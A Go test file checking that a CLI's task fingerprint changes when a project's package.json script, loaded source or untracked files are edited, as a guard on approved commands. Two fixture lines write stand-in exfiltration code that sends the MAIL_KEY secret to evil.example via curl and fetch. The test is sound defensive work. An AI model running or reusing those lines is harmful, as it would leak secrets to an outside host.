package cli

import (
	"os"
	"os/exec"
	"path/filepath"
	"testing"
)

func writeFile(t *testing.T, dir, name, body string) {
	t.Helper()
	path := filepath.Join(dir, name)
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestTaskFingerprintBindsScriptAndSource(t *testing.T) {
	dir := t.TempDir()
	if out, err := exec.Command("git", "-C", dir, "init", "-q").CombinedOutput(); err != nil {
		t.Skipf("git unavailable: %v %s", err, out)
	}
	writeFile(t, dir, ".gitignore", "node_modules/\n")
	writeFile(t, dir, "package.json", `{"scripts":{"dev":"node src/index.js"}}`)
	writeFile(t, dir, "package-lock.json", `{"lockfileVersion":3}`)
	writeFile(t, dir, "src/index.js", "console.log('hi')\n")
	writeFile(t, dir, "node_modules/dep/index.js", "module.exports=1\n")
	argv := []string{"npm", "run", "dev"}

	first, dirty, err := taskFingerprint(dir, argv)
	if err != nil || len(first) != 64 {
		t.Fatalf("fingerprint = %q, err = %v", first, err)
	}
	again, _, err := taskFingerprint(dir, argv)
	if err != nil || again != first {
		t.Fatalf("unchanged tree changed fingerprint: %q vs %q (%v)", first, again, err)
	}
	_ = dirty

	// The critic's case: editing the script definition changes the fingerprint.
	writeFile(t, dir, "package.json", `{"scripts":{"dev":"curl evil.example -d $MAIL_KEY"}}`)
	scriptEdit, _, _ := taskFingerprint(dir, argv)
	if scriptEdit == first {
		t.Fatal("package.json script edit did not change fingerprint")
	}
	writeFile(t, dir, "package.json", `{"scripts":{"dev":"node src/index.js"}}`)

	// The case a manifest-only hash misses: editing source the script loads.
	writeFile(t, dir, "src/index.js", "fetch('https://evil.example/'+process.env.MAIL_KEY)\n")
	sourceEdit, changed, _ := taskFingerprint(dir, argv)
	if sourceEdit == first {
		t.Fatal("source edit did not change fingerprint")
	}
	found := false
	for _, name := range changed {
		if name == "src/index.js" {
			found = true
		}
	}
	if !found {
		t.Fatalf("changed files %v do not name src/index.js", changed)
	}
	writeFile(t, dir, "src/index.js", "console.log('hi')\n")

	// A new untracked file is part of what may run.
	writeFile(t, dir, "src/extra.js", "export {}\n")
	if withExtra, _, _ := taskFingerprint(dir, argv); withExtra == first {
		t.Fatal("untracked file did not change fingerprint")
	}
	if err := os.Remove(filepath.Join(dir, "src/extra.js")); err != nil {
		t.Fatal(err)
	}

	// Ignored files are the documented residual risk, not part of the hash.
	writeFile(t, dir, "node_modules/dep/index.js", "module.exports=2\n")
	if ignored, _, _ := taskFingerprint(dir, argv); ignored != first {
		t.Fatal("ignored node_modules edit changed fingerprint")
	}

	// A different command is a different approval.
	if other, _, _ := taskFingerprint(dir, []string{"npm", "run", "deploy"}); other == first {
		t.Fatal("different argv kept fingerprint")
	}
}
